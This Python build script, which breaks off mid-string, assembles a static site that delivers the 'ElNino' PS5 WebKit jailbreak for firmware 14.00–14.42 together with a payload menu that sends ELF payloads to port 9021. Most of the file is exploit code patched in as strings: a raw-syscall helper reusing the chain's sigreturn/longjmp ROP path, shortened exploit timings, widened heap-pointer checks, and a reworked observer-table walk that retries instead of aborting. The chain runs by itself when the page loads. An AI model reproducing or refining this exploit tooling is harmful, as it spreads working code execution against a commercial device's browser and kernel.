#!/usr/bin/env python3
"""
Build the static site for the ElNino Payload Menu PKG.

Usage:
  tools/build_site.py [--stage build/site]

The stage starts as the pinned upstream ElNino page (site/elnino, commit
d4d069d) and gets a small overlay:
  - index.html: page title, custom hero header,
    clear-cache toolbar, payload menu section (shown from the first load, also
    before the jailbreak), menu.css, jailbreak.css, a local-only src/main.js
    loader (no external fallback), src/menu.js and src/jailbreak.js. The chain
    starts by itself when the page loads; the offline cache fills in the
    background while the chain runs.
  - index.html manifest="/elnino.appcache" and elnino.appcache: an HTML5
    AppCache manifest that lists every staged file. The PS5 browser keeps the
    page, scripts, elfldr.elf and payloads offline after the first online load.

deploy.json serves the stage directory as static assets for the Freebuff site
that the PKG deeplink opens.
"""

import argparse
import hashlib
import json
import re
import shutil
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
ELNINO_SRC = ROOT / "site" / "elnino"
MENU_SRC = ROOT / "site" / "menu"
PAYLOAD_SRC = ROOT / "payloads"
ELNINO_COMMIT = "d4d069df6a87c93348f87028e94632df291490c2"
# Files in the upstream checkout that are not part of the site: local notes,
# the upstream license and the upstream local-host helper.
SKIP_ELNINO_FILES = {"README.upstream.md", "UPSTREAM.txt", "LICENSE", "tools/host.js"}
PAGE_TITLE = "ElNino Payload Menu \u2014 PS5 14.00 \u2013 14.42"
APP_CACHE_MANIFEST = "elnino.appcache"
APP_CACHE_INDEX = "index.html"
# Files that are not staged at all. boot.js is an unused copy of the upstream
# boot script (main.js loads boot.fast.js, or boot.original.js only when the
# URL has ?full=1, ?debug=1 or ?slow=1, and URL options need the network).
# boot.original.js is the slow upstream timing; the fast timings with ?safe=1
# on boot.fast.js do the same check, so both files are dropped from the site
# and the offline cache stays at about 9.2 MB, below the ~9.4 MB that is known
# to fit in the PS5 browser's AppCache. Keeping them out keeps the site
# package small and complete.
APP_CACHE_ONLINE_ONLY = ("src/native/boot.js", "src/native/boot.original.js")
# Known size that fits in the PS5 browser's AppCache is about 9.4 MB. The
# build fails if the cached files grow past this limit; payloads marked
# needsInternet in payloads.json stay out of the cache for that reason.
APP_CACHE_MAX_BYTES = 9_400_000
# Firmware files preloaded with the HTML: skin files for every supported
# firmware, so offsets and calibration are ready when src/main.js asks for
# them. stage_site checks that this list matches payloads.json.
PRELOAD_FIRMWARES = ("14.00", "14.10", "14.20", "14.22", "14.23", "14.40", "14.42")
# Auto-load transport for the payload menu: boot.fast.js exposes one raw-syscall
# helper that reuses the exploit chain's own triggerK1 -> sigreturn -> syscall
# -> longjmp path. src/menu.js calls it for socket/connect/write/close instead
# of ElNino's generic native_call() path, which the FontRanges chain never uses.
BOOT_P12_FRAME_ANCHOR = (
    b"      stage_write64(stage_view, UC_OFF + 0x78, sysno);\r\n"
    b"    };\r\n"
    b"\r\n"
    b"if (false) {\r\n"
)
ELNO_CHAIN_SYSCALL_HELPER = (
    b"\r\n"
    b"    // Payload menu helper: run one raw syscall through the same sigreturn path the chain\r\n"
    b"    // uses (seed the sigframe, triggerK1 -> sigreturn -> syscall -> longjmp, read RESULT).\r\n"
    b"    // The syscall ends with longjmp(JMPBUF_ORIG), which restores the JSC callee-saved\r\n"
    b"    // registers (frame pointer rbp = JS call frame) saved by the boot chain's setjmp.\r\n"
    b"    // That save only fits the boot chain's own JS/C stack frame, so the helper captures\r\n"
    b"    // again in its own frame first: capture and trigger then share this call's depth.\r\n"
    b"    window.elnino_chain_syscall = (sysno, a0, a1, a2, a3, a4, a5) => {\r\n"
    b"      triggerK1(stage.backing + JMPBUF_ORIG, targets.setjmp_fn);\r\n"
    b"      p12_frame(sysno, a0, a1, a2, a3, a4, a5);\r\n"
    b"      seed_result(RESULT_OFF);\r\n"
    b"      seed_result(SIGFAIL_OFF);\r\n"
    b"      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);\r\n"
    b"      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);\r\n"
    b"      const elnoLo = stage_view.getUint32(RESULT_OFF, true);\r\n"
    b"      const elnoHi = stage_view.getUint32(RESULT_OFF + 4, true);\r\n"
    b"      return BigInt.asIntN(64, (BigInt(elnoHi) << 32n) | BigInt(elnoLo));\r\n"
    b"    };\r\n"
    b"\r\n"
)

# The payload menu is part of the page from the first load, also before the
# jailbreak, so the payload list is always on the page. Send buttons need the
# chain: a press before the jailbreak reports that and sends nothing. After a
# successful chain, src/menu.js switches the page to the compact jailbroken
# layout (html/body class menu-open) and the status chip reads Jailbroken.
MENU_SECTION = (
    '      <section id="payload-menu" class="payload-menu" aria-label="Payload menu">\n'
    '        <div class="payload-menu-head">\n'
    '          <div>\n'
    '            <h2>Payload menu</h2>\n'
    '            <p class="payload-menu-sub" id="payload-menu-sub">Run the jailbreak above, then choose a payload to send to the ELF loader on port 9021.</p>\n'
    '          </div>\n'
    '          <div class="payload-menu-badges">\n'
    '            <span class="payload-chip chip-fw" id="payload-menu-fw">Your PS5: firmware detecting...</span>\n'
    '            <span class="payload-chip chip-warn" id="payload-menu-status">Not jailbroken yet</span>\n'
    '            <span class="payload-chip chip-warn" id="payload-menu-offline">Offline: checking</span>\n'
    '          </div>\n'
    '        </div>\n'
    '        <p class="payload-menu-note" id="payload-menu-note"></p>\n'
    '        <p class="elno-jailbreak-note" id="elno-jailbreak-note">The jailbreak takes 3 seconds.</p>\n'
    '        <div class="elno-autoload" id="elno-autoload">\n'
    '          <button type="button" class="elno-tool-btn elno-autoload-btn" id="elno-autoload-toggle" aria-pressed="false">Auto-send Payload Manager: off</button>\n'
    '          <p class="elno-autoload-warn" id="elno-autoload-warn">Warning: with this on, the page sends Payload Manager to the ELF loader on port 9021 by itself right after the jailbreak. It does not redirect the page. Whatever happens is not my fault.</p>\n'
    '        </div>\n'
    '        <p class="elno-rgb" id="elno-rgb" role="status">Jailbreak site upgraded by kaister made by ascend and breadjs</p>\n'
    '        <div id="payload-menu-body" class="payload-menu-body">\n'
    '          <p class="payload-menu-loading">Loading payload list...</p>\n'
    '        </div>\n'
    '        <p class="payload-menu-foot">Compatibility checked on 24 Dec 2026. Labels follow the firmware '
    'your PS5 reports: ElNino supports 14.00\u201314.42. Each payload comes from its own project '
    '(see the source link on each card). Payloads marked Needs internet are not saved in the offline cache: '
    'send them while the PS5 is online.</p>\n'
    '      </section>\n'
    '\n'
)

# Short note above the tools row: during the ElNino chain the PS5 browser
# shows its own "This page is not responding. Stop loading it?" prompt. Press
# No (Non) and wait; restart the PS5 if the logs stop.
HINT_SECTION = (
    '      <aside class="elno-hint" id="elno-hint" role="note">\n'
    '        <strong>If the PS5 asks "This page is not responding. Stop loading it?"</strong> '
    '(in French: "Cette page ne r\u00e9pond pas. Arr\u00eater son chargement ?") '
    'press <strong>No</strong> (<strong>Non</strong>) and wait. '
    'If the logs stop, restart the PS5 and retry.\n'
    '      </aside>\n'
)

# Always-visible toolbar above the payload menu: Clear cache and cookies,
# Reload page, Check ELF loader and Copy logs (wired in src/menu.js). All work
# also before the jailbreak; the loader check reports that Send needs the
# chain. Users who get an error can reset the site data here.
TOOLS_SECTION = (
    '      <div class="elno-tools" id="elno-tools">\n'
    '        <button type="button" class="elno-tool-btn" id="elno-clear-cache">Clear cache and cookies</button>\n'
    '        <button type="button" class="elno-tool-btn" id="elno-reload">Reload page</button>\n'
    '        <button type="button" class="elno-tool-btn" id="elno-check-loader">Check ELF loader</button>\n'
    '        <button type="button" class="elno-tool-btn" id="elno-copy-logs">Copy logs</button>\n'
            '        <span class="elno-tool-msg" id="elno-clear-msg" role="status"></span>\n'
        '      </div>\n'
)

# Custom page header (replaces the upstream ElNino header): logo, title,
# creators, firmware range chip and the credits note. The real ElNino chain
# starts by itself on page load (src/jailbreak.js calls window.elnoStartChain);
# its debug output stays in the upstream log console.
UPSTREAM_INTRO = """      <header class="intro">
        <div class="brand-row">
          <img class="project-logo" src="project-logo.png" alt="ElNino" />
          <div class="brand-copy">
            <h1>ElNino</h1>
            <p class="creators">by <strong>BreadJS</strong>, <strong>Ascend</strong> &amp; <strong>GK1899</strong></p>
            <p class="fw-detect" id="fw-detect" aria-live="polite" hidden>Detecting firmware…</p>
          </div>
        </div>
        <div class="credits-area">
          <div class="credits" aria-label="Credits">
            <p><strong>SSN (Jaden Miller)</strong> — Gave us userland R/W</p>
            <p><strong>TFujiwara</strong> — Gave NaN subscription for GLM 5.3</p>
            <p><strong>discodrew</strong> — For using Claude subscription</p>
          </div>
          <aside class="community-thanks" aria-label="Community thanks">
            <strong>UnknownLabs community</strong>
            <span>Thanks for the ride and the fun calls.</span>
          </aside>
        </div>
      </header>"""

HERO_SECTION = """      <header class="intro elno-hero" id="elno-hero">
        <div class="elno-hero-head">
          <div class="brand-row">
            <img class="project-logo" src="project-logo.png" alt="ElNino" />
            <div class="brand-copy">
              <h1>ElNino</h1>
              <p class="creators">custom jailbreak page &middot; chain by <strong>BreadJS</strong>, <strong>Ascend</strong> &amp; <strong>GK1899</strong></p>
              <p class="fw-detect" id="fw-detect" aria-live="polite" hidden>Detecting firmware&hellip;</p>
            </div>
          </div>
          <div class="elno-hero-chips">
            <span class="elno-hero-chip elno-hero-chip-dim">PS5 14.00 &ndash; 14.42</span>
          </div>
        </div>

        <details class="elno-credits">
          <summary>Credits</summary>
          <p><strong>SSN (Jaden Miller)</strong> &mdash; Gave us userland R/W &middot; <strong>TFujiwara</strong> &mdash; Gave NaN subscription for GLM 5.3 &middot; <strong>discodrew</strong> &mdash; For using Claude subscription</p>
          <p><strong>UnknownLabs community</strong> &mdash; Thanks for the ride and the fun calls.</p>
        </details>
      </header>"""

OLD_BOOTSTRAP = (
    "    <script>\n"
    "      (function () {\n"
    "        // Primary: the src/main.js next to this page. On some hosts (e.g. the\n"
    "        // manuals.playstation.net redirect) that relative load intermittently\n"
    "        // fails, so fall back to the canonical GitHub Pages copy.\n"
    "        const FALLBACK = 'https://breadjs.github.io/elnino/src/main.js';\n"
    "        const cacheBust = '?v=' + Date.now();\n"
    "\n"
    "        function load(src, onerror) {\n"
    "          const script = document.createElement('script');\n"
    "          script.src = src + cacheBust;\n"
    "          script.async = false;\n"
    "          if (onerror) script.onerror = onerror;\n"
    "          document.body.appendChild(script);\n"
    "        }\n"
    "\n"
    "        load('src/main.js', function () {\n"
    "          load(FALLBACK);\n"
    "        });\n"
    "      })();\n"
    "    </script>\n"
)
NEW_BOOTSTRAP = (
    '    <script defer src="src/menu.js"></script>\n'
    '    <script defer src="src/jailbreak.js"></script>\n'
    "    <script>\n"
    "      (function () {\n"
    "        window.__PS5_SAFE_TIMING = /(?:\\?|&)safe=1\\b/.test(window.location.search);\n"
    "        window.__ELNO_JB_T0 = 0;\n"
    "        window.__ELNO_BUILD = '__ELNO_BUILD__';\n"
    "        // src/jailbreak.js calls window.elnoStartChain() by itself when the\n"
    "        // page loads. src/main.js is loaded once; the start time is set then,\n"
    "        // so the reported time covers the chain only. The offline cache\n"
    "        // (elnino.appcache, about 9 MB) fills in the background in the browser\n"
    "        // process: there is no wait for it, so the chain starts at page load.\n"
    "        window.elnoStartChain = function () {\n"
    "          if (window.__ELNO_CHAIN_STARTED) return false;\n"
    "          window.__ELNO_CHAIN_STARTED = true;\n"
    "          window.__ELNO_JB_T0 = Date.now();\n"
    "          var script = document.createElement('script');\n"
    "          script.src = 'src/main.js';\n"
    "          script.async = false;\n"
    "          script.onerror = function () {\n"
    "            if (typeof window.elnoJailbreakFail === 'function') {\n"
    "              window.elnoJailbreakFail('The jailbreak scripts did not load.');\n"
    "            }\n"
    "          };\n"
    "          document.body.appendChild(script);\n"
    "          return true;\n"
    "        };\n"
    "      })();\n"
    "    </script>\n"
)

# ---------------------------------------------------------------------------
# Fast timing for boot.fast.js. The fast path keeps the chain's own order and
# logic; it only shortens the fixed settle waits: 1 ms instead of 100 ms per
# GPU wait (the first GPU submit wait included), 2% of each busy spin, 10 ms
# instead of 1 s for the one long GPU DMA wait, 2 ms instead of 80 ms per
# FontRanges walk yield, 4 ms instead of 100 ms for the two FontRanges stage
# delays, 2 ms instead of 25 ms before calibration and 2 ms instead of 16 ms
# before the exploit trigger. ?safe=1 restores the upstream timings for one
# load.
# ---------------------------------------------------------------------------
FAST_SPIN_OLD = (
    "const p12fdSpin = (ms) => { const p12fdUntil = Date.now() + ms; while (Date.now() < p12fdUntil) {} };"
)
FAST_SPIN_NEW = (
    "const p12fdFastTiming = () => (typeof window !== 'undefined' && !window.__PS5_SAFE_TIMING);\n"
    "const p12fdSpin = (ms) => { const p12fdMs = p12fdFastTiming() ? Math.max(1, Math.ceil(ms * 0.02)) : ms; const p12fdUntil = Date.now() + p12fdMs; while (Date.now() < p12fdUntil) {} };"
)
FAST_WAIT_INIT_OLD = "    let p12WaitNs = 100000000;"
FAST_WAIT_INIT_NEW = (
    "    let p12WaitNs = (typeof window !== 'undefined' && window.__PS5_SAFE_TIMING) ? 100000000 : 1000000;"
)
FAST_WAIT_RESTORE_OLD = (
    " p12WaitNs = 100000000;\n"
    " stage_write64(stage_view, p12_ts_off, 0);\n"
    " stage_write64(stage_view, p12_ts_off + 8, p12WaitNs);"
)
FAST_WAIT_RESTORE_NEW = (
    " p12WaitNs = (typeof window !== 'undefined' && window.__PS5_SAFE_TIMING) ? 100000000 : 1000000;\n"
    " stage_write64(stage_view, p12_ts_off, 0);\n"
    " stage_write64(stage_view, p12_ts_off + 8, p12WaitNs);"
)
FAST_GPU_LONG_OLD = " p12WaitNs = 1000000000;\n"
FAST_GPU_LONG_NEW = (
    " p12WaitNs = (typeof window !== 'undefined' && !window.__PS5_SAFE_TIMING) ? 10000000 : 1000000000;\n"
)
FAST_GPU_FIRST_OLD = (
    "    stage_write64(stage_view, p12_ts_off + 8, 100000000);\n"
    "\n"
    "    p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);"
)
FAST_GPU_FIRST_NEW = (
    "    stage_write64(stage_view, p12_ts_off + 8, (typeof window !== 'undefined' && !window.__PS5_SAFE_TIMING) ? 1000000 : 100000000);\n"
    "\n"
    "    p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);"
)
FR_YIELD_OLD = (
    "function fr_yield(ms) {\n"
    "  return new Promise((resolve) => setTimeout(resolve, ms));\n"
    "}\n"
    "\n"
    "async function fr_async_redirect(address, label) {\n"
    "  fr_sync_redirect(address, label);\n"
    "  await fr_yield(80);\n"
    "}"
)
FR_YIELD_NEW = (
    "function fr_yield(ms) {\n"
    "  const frFast = typeof window !== 'undefined' && !window.__PS5_SAFE_TIMING;\n"
    "  return new Promise((resolve) => setTimeout(resolve, frFast ? Math.max(1, Math.ceil(ms * 0.025)) : ms));\n"
    "}\n"
    "\n"
    "async function fr_async_redirect(address, label) {\n"
    "  fr_sync_redirect(address, label);\n"
    "  await fr_yield(80);\n"
    "}"
)
FR_STAGE_DELAY_OLD = "}, 100);"
FR_STAGE_DELAY_NEW = "}, (typeof window !== 'undefined' && window.__PS5_SAFE_TIMING) ? 100 : 4);"
# Fast timing for src/webkit/arw.js: the pause after the heap winner is found
# before calibration, and the pause before the exploit trigger starts.
ARW_CAL_TIMER_OLD = "  setTimeout(run_calibration, 25);\n"
ARW_CAL_TIMER_NEW = "  setTimeout(run_calibration, (typeof window !== 'undefined' && !window.__PS5_SAFE_TIMING) ? 2 : 25);\n"
ARW_TRIGGER_TIMER_OLD = "  setTimeout(start_exploit, 16);\n"
ARW_TRIGGER_TIMER_NEW = "  setTimeout(start_exploit, (typeof window !== 'undefined' && !window.__PS5_SAFE_TIMING) ? 2 : 16);\n"
# WebKit heap range checks: the upstream snapshot keeps the old 0x1002000000 cap
# in the arw range checks, while is_heap_pointer already allows up to
# 0x1080000000. Widen every 0x1002000000 cap to the same 0x1080000000 limit so
# the address range works across regions; the fast timings stay untouched.
ARW_RANGE_OLD = "0x1002000000"
ARW_RANGE_NEW = "0x1080000000"
# Time marker: the success log splits the total into the WebKit walk and the
# native chain that starts when the handoff is ready.
FR_HANDOFF_BOOT_OLD = (
    "    fr_log('HANDOFF_READY', 'wrapper=0x' + hex64(found.weak_face) + '|backing=0x' + hex64(found.backing) + '|cf=0x' + hex64(fr_cf));\n"
    "    boot_native_stage(fr_handoff).catch((error) => verdict('STAGE_BOOT|' + String((error && error.message) || error).slice(0, 120), 'fail'));"
)
FR_HANDOFF_BOOT_NEW = (
    "    fr_log('HANDOFF_READY', 'wrapper=0x' + hex64(found.weak_face) + '|backing=0x' + hex64(found.backing) + '|cf=0x' + hex64(fr_cf));\n"
    "    window.__ELNO_T_NATIVE = Date.now();\n"
    "    boot_native_stage(fr_handoff).catch((error) => verdict('STAGE_BOOT|' + String((error && error.message) || error).slice(0, 120), 'fail'));"
)

# ---------------------------------------------------------------------------
# Observer-table walk overlay for src/webkit/fontranges-entry.js.
# Upstream takes the first weak pointer in the observer table and aborts with
# invalid-callable-wrapper when that entry's back pointer or wrapper pointer
# does not match. The overlay collects every weak-pointer entry in the table
# (up to 64 buckets), tries them in order, keeps a heap wrapper whose back
# pointer differs as a fallback (FUNCTION mode still checks its vtable against
# module + FR_FUNCTION_AP_RVA), and puts the pointer values in the abort
# message so the on-screen log says which check failed.
# ---------------------------------------------------------------------------
FR_STATE_OLD = "let fr_handoff = null;"
FR_STATE_NEW = (
    "let fr_handoff = null;\n"
    "// Payload-menu overlay: observer-table walk state (candidate entries, a\n"
    "// back-pointer fallback, and the wrappers already tried).\n"
    "let fr_candidates = [];\n"
    "let fr_candidate_pos = 0;\n"
    "let fr_obs_table_buckets = 8;\n"
    "let fr_wrapper_fallback = null;\n"
    "let fr_tried_wrappers = [];"
)
FR_HELPERS_OLD = (
    "function fr_abort(reason) {\n"
    "  try {\n"
    "    delete FontFace.prototype.then;\n"
    "  } catch (ignore) {}\n"
    "  fr_log('ABORT', reason);\n"
    "  verdict(reason, 'fail');\n"
    "}"
)
FR_HELPERS_NEW = FR_HELPERS_OLD + (
    "\n\n"
    "// Payload-menu overlay: compact abort detail (fits the on-screen log line):\n"
    "// reason, back-pointer OK/BAD, whether the wrapper pointer is in the heap,\n"
    "// candidate index, and the raw pointer values.\n"
    "function fr_walk_note(reason, wl, wh, bl, bh, back_ok) {\n"
    "  let note = reason + '|cand=' + (fr_candidate_pos + 1) + '/' + Math.max(fr_candidates.length, 1);\n"
    "  if (wl !== undefined) {\n"
    "    note += '|back=' + (back_ok ? 'OK' : 'BAD') + '|wheap=' + (fr_is_heap(wl, wh) ? 1 : 0);\n"
    "    note += '|w=' + fr_ptr_text(wl, wh) + '|backp=' + fr_ptr_text(bl, bh);\n"
    "  }\n"
    "  if (fr_obs_impl) note += '|impl=' + fr_ptr_text(fr_obs_impl.lo, fr_obs_impl.hi);\n"
    "  if (fr_observer) note += '|obs=' + fr_ptr_text(fr_observer.lo, fr_observer.hi);\n"
    "  return note;\n"
    "}\n\n"
    "function fr_wrapper_seen(lo, hi) {\n"
    "  for (let i = 0; i < fr_tried_wrappers.length; i++) {\n"
    "    if (fr_tried_wrappers[i].lo === lo && fr_tried_wrappers[i].hi === hi) return true;\n"
    "  }\n"
    "  return false;\n"
    "}\n\n"
    "async function fr_use_wrapper(lo, hi, label) {\n"
    "  fr_tried_wrappers.push({ lo: lo, hi: hi });\n"
    "  fr_wrapper = { lo: lo, hi: hi };\n"
    "  fr_walk_mode = 'FUNCTION';\n"
    "  await fr_async_redirect(fr_ptr(lo, hi), label || 'ORIG-WRAPPER');\n"
    "  return true;\n"
    "}\n\n"
    "async function fr_try_next_candidate(reason) {\n"
    "  fr_log('CANDIDATE-RETRY', reason);\n"
    "  if (fr_candidate_pos + 1 < fr_candidates.length) {\n"
    "    fr_candidate_pos++;\n"
    "    fr_walk_mode = 'OBSERVER-IMPL';\n"
    "    await fr_async_redirect(fr_ptr(fr_obs_table.lo, fr_obs_table.hi), 'OBSERVER-TABLE');\n"
    "    return true;\n"
    "  }\n"
    "  if (fr_wrapper_fallback && !fr_wrapper_seen(fr_wrapper_fallback.lo, fr_wrapper_fallback.hi)) {\n"
    "    const fb = fr_wrapper_fallback;\n"
    "    fr_wrapper_fallback = null;\n"
    "    fr_log('FALLBACK-WRAPPER', fr_ptr_text(fb.lo, fb.hi));\n"
    "    return await fr_use_wrapper(fb.lo, fb.hi, 'ORIG-WRAPPER');\n"
    "  }\n"
    "  fr_abort(reason);\n"
    "  return false;\n"
    "}"
)
FR_CHECK_OLD = (
    "    if (vt_ok && otl !== 0 && fr_is_heap(otl, oth)) {\n"
    "      fr_obs_client = fr_current_client;\n"
    "      fr_obs_table = { lo: otl, hi: oth };\n"
    "      fr_walk_mode = 'OBSERVER-IMPL';\n"
    "      await fr_async_redirect(fr_ptr(otl, oth), 'OBSERVER-TABLE');\n"
    "      return true;\n"
    "    }"
)
FR_CHECK_NEW = (
    "    if (vt_ok && otl !== 0 && fr_is_heap(otl, oth)) {\n"
    "      fr_obs_client = fr_current_client;\n"
    "      fr_obs_table = { lo: otl, hi: oth };\n"
    "      fr_candidates = [];\n"
    "      fr_candidate_pos = 0;\n"
    "      fr_wrapper_fallback = null;\n"
    "      fr_tried_wrappers = [];\n"
    "      fr_obs_table_buckets = 8;\n"
    "      const frTableSize = fr_u32(S, 0x60);\n"
    "      if (frTableSize >= 8 && frTableSize <= 64 && (frTableSize & (frTableSize - 1)) === 0) {\n"
    "        fr_obs_table_buckets = frTableSize;\n"
    "      }\n"
    "      fr_walk_mode = 'OBSERVER-IMPL';\n"
    "      await fr_async_redirect(fr_ptr(otl, oth), 'OBSERVER-TABLE');\n"
    "      return true;\n"
    "    }"
)
FR_IMPL_OLD = (
    "  if (fr_walk_mode === 'OBSERVER-IMPL') {\n"
    "    let il = 0;\n"
    "    let ih = 0;\n"
    "    for (let ob = 0; ob < 8; ob++) {\n"
    "      const plo = fr_u32(S, ob * 8);\n"
    "      const phi = fr_u32(S, ob * 8 + 4);\n"
    "      if (fr_is_heap(plo, phi)) {\n"
    "        il = plo;\n"
    "        ih = phi;\n"
    "        break;\n"
    "      }\n"
    "    }\n"
    "    fr_log('OBSERVER-WEAKPTR', fr_ptr_text(il, ih));\n"
    "    if (!il) {\n"
    "      fr_abort('no-observer-weakptr');\n"
    "      return false;\n"
    "    }\n"
    "    fr_obs_impl = { lo: il, hi: ih };\n"
    "    fr_walk_mode = 'OBSERVER';\n"
    "    await fr_async_redirect(fr_ptr(il, ih), 'OBSERVER-IMPL');\n"
    "    return true;\n"
    "  }"
)
FR_IMPL_NEW = (
    "  if (fr_walk_mode === 'OBSERVER-IMPL') {\n"
    "    if (!fr_candidates.length) {\n"
    "      for (let ob = 0; ob < fr_obs_table_buckets; ob++) {\n"
    "        const plo = fr_u32(S, ob * 8);\n"
    "        const phi = fr_u32(S, ob * 8 + 4);\n"
    "        if (fr_is_heap(plo, phi)) fr_candidates.push({ lo: plo, hi: phi });\n"
    "      }\n"
    "    }\n"
    "    if (!fr_candidates.length || fr_candidate_pos >= fr_candidates.length) {\n"
    "      fr_log('OBSERVER-WEAKPTR', '0x0000000000000000');\n"
    "      fr_abort(fr_walk_note('no-observer-weakptr'));\n"
    "      return false;\n"
    "    }\n"
    "    const il = fr_candidates[fr_candidate_pos].lo;\n"
    "    const ih = fr_candidates[fr_candidate_pos].hi;\n"
    "    fr_log('OBSERVER-WEAKPTR', fr_ptr_text(il, ih));\n"
    "    fr_obs_impl = { lo: il, hi: ih };\n"
    "    fr_walk_mode = 'OBSERVER';\n"
    "    await fr_async_redirect(fr_ptr(il, ih), 'OBSERVER-IMPL');\n"
    "    return true;\n"
    "  }"
)
FR_OBSERVER_OLD = (
    "  if (fr_walk_mode === 'OBSERVER') {\n"
    "    const ol = fr_u32(S, 8);\n"
    "    const oh = fr_u32(S, 12);\n"
    "    fr_log('OBSERVER', fr_ptr_text(ol, oh));\n"
    "    if (!fr_is_heap(ol, oh) || (fr_obs_impl && ol === fr_obs_impl.lo)) {\n"
    "      fr_abort('invalid-observer');\n"
    "      return false;\n"
    "    }\n"
    "    fr_observer = { lo: ol, hi: oh };\n"
    "    fr_walk_mode = 'WRAPPER';\n"
    "    await fr_async_redirect(fr_ptr(ol, oh), 'OBSERVER');\n"
    "    return true;\n"
    "  }"
)
FR_OBSERVER_NEW = (
    "  if (fr_walk_mode === 'OBSERVER') {\n"
    "    const ol = fr_u32(S, 8);\n"
    "    const oh = fr_u32(S, 12);\n"
    "    fr_log('OBSERVER', fr_ptr_text(ol, oh));\n"
    "    if (!fr_is_heap(ol, oh) || (fr_obs_impl && ol === fr_obs_impl.lo)) {\n"
    "      return await fr_try_next_candidate('invalid-observer|obs=' + fr_ptr_text(ol, oh));\n"
    "    }\n"
    "    fr_observer = { lo: ol, hi: oh };\n"
    "    fr_walk_mode = 'WRAPPER';\n"
    "    await fr_async_redirect(fr_ptr(ol, oh), 'OBSERVER');\n"
    "    return true;\n"
    "  }"
)
FR_WRAPPER_OLD = (
    "  if (fr_walk_mode === 'WRAPPER') {\n"
    "    const wl = fr_u32(S, 8);\n"
    "    const wh = fr_u32(S, 12);\n"
    "    fr_log('ORIG-WRAPPER', fr_ptr_text(wl, wh));\n"
    "    const bl = fr_u32(S, 0);\n"
    "    const bh = fr_u32(S, 4);\n"
    "    const back_ok = fr_obs_impl && bl === fr_obs_impl.lo && (bh & 0xffff) === (fr_obs_impl.hi & 0xffff);\n"
    "    fr_log('OBSERVER-IMPL-BACKPTR', fr_ptr_text(bl, bh) + (back_ok ? '=OK' : '=BAD'));\n"
    "    if (!fr_is_heap(wl, wh) || (fr_observer && wl === fr_observer.lo) || !back_ok) {\n"
    "      fr_abort('invalid-callable-wrapper');\n"
    "      return false;\n"
    "    }\n"
    "    fr_wrapper = { lo: wl, hi: wh };\n"
    "    fr_walk_mode = 'FUNCTION';\n"
    "    await fr_async_redirect(fr_ptr(wl, wh), 'ORIG-WRAPPER');\n"
    "    return true;\n"
    "  }"
)
FR_WRAPPER_NEW = (
    "  if (fr_walk_mode === 'WRAPPER') {\n"
    "    const wl = fr_u32(S, 8);\n"
    "    const wh = fr_u32(S, 12);\n"
    "    fr_log('ORIG-WRAPPER', fr_ptr_text(wl, wh));\n"
    "    const bl = fr_u32(S, 0);\n"
    "    const bh = fr_u32(S, 4);\n"
    "    const back_ok = fr_obs_impl && bl === fr_obs_impl.lo && (bh & 0xffff) === (fr_obs_impl.hi & 0xffff);\n"
    "    fr_log('OBSERVER-IMPL-BACKPTR', fr_ptr_text(bl, bh) + (back_ok ? '=OK' : '=BAD'));\n"
    "    const note = fr_walk_note('invalid-callable-wrapper', wl, wh, bl, bh, back_ok);\n"
    "    if (!fr_is_heap(wl, wh) || (fr_observer && wl === fr_observer.lo)) {\n"
    "      return await fr_try_next_candidate(note);\n"
    "    }\n"
    "    if (!back_ok) {\n"
    "      // The wrapper is a heap pointer, but the back pointer differs from this\n"
    "      // table entry. Keep it as a fallback; FUNCTION mode checks its vtable.\n"
    "      if (!fr_wrapper_fallback && !fr_wrapper_seen(wl, wh)) fr_wrapper_fallback = { lo: wl, hi: wh };\n"
    "      return await fr_try_next_candidate(note);\n"
    "    }\n"
    "    if (fr_wrapper_seen(wl, wh)) {\n"
    "      return await fr_try_next_candidate(fr_walk_note('wrapper-loop', wl, wh, bl, bh, back_ok));\n"
    "    }\n"
    "    return await fr_use_wrapper(wl, wh, 'ORIG-WRAPPER');\n"
    "  }"
)
FR_FUNCTION_OLD = (
    "    if (vt.lo !== ap.lo || vt.hi !== ap.hi) {\n"
    "      fr_abort('function-vtable-mismatch');\n"
    "      return false;\n"
    "    }"
)
FR_FUNCTION_NEW = (
    "    if (vt.lo !== ap.lo || vt.hi !== ap.hi) {\n"
    "      const vnote = 'function-vtable-mismatch|vt=' + fr_ptr_text(vt.lo, vt.hi) + '|ap=' + fr_ptr_text(ap.lo, ap.hi);\n"
    "      return await fr_try_next_candidate(vnote);\n"
    "    }"
)

# ---------------------------------------------------------------------------
# Core scripts load together too: core.js defines the logger and the version
# helper, supported.js defines SUPPORTED_FIRMWARES; neither waits for the other.
# ---------------------------------------------------------------------------
MAIN_CORE_OLD = (
    "  await load_script('src/core.js');\n"
    "  logger.init();\n"
    "\n"
    "  version.init();\n"
    "\n"
    "  await load_script('src/firmware/supported.js');\n"
)
MAIN_CORE_NEW = (
    "  await load_scripts_parallel(['src/core.js', 'src/firmware/supported.js']);\n"
    "  logger.init();\n"
    "\n"
    "  version.init();\n"
)

# ---------------------------------------------------------------------------
# Parallel script loading for src/main.js. Scripts inserted with async = false
# run in insertion order, so the chain files still run in the original order.
# ---------------------------------------------------------------------------
MAIN_LOADER_OLD = (
    "    document.head.appendChild(script);\n"
    "  });\n"
    "}\n"
    "//#endregion\n"
    "\n"
    "//#region Bootstrap\n"
)
MAIN_LOADER_NEW = (
    "    document.head.appendChild(script);\n"
    "  });\n"
    "}\n"
    "\n"
    "// Load several scripts at once. They are inserted in this order with\n"
    "// async = false, so they still execute in the order given, but the network\n"
    "// requests overlap instead of waiting for each other.\n"
    "function load_scripts_parallel(sources) {\n"
    "  const pending = sources.map((source) => {\n"
    "    let src = source;\n"
    "    if (CHAIN_BASE && src.indexOf('://') === -1) {\n"
    "      src = CHAIN_BASE + src;\n"
    "    }\n"
    "    return new Promise((resolve, reject) => {\n"
    "      const script = document.createElement('script');\n"
    "      script.async = false;\n"
    "      const timer = setTimeout(() => {\n"
    "        cleanup();\n"
    "        reject(new Error(`Timeout loading script: ${src}`));\n"
    "      }, LOAD_TIMEOUT_MS);\n"
    "\n"
    "      function cleanup() {\n"
    "        clearTimeout(timer);\n"
    "        script.onload = null;\n"
    "        script.onerror = null;\n"
    "        script.remove();\n"
    "      }\n"
    "\n"
    "      script.src = src;\n"
    "      script.onload = () => {\n"
    "        cleanup();\n"
    "        resolve();\n"
    "      };\n"
    "      script.onerror = () => {\n"
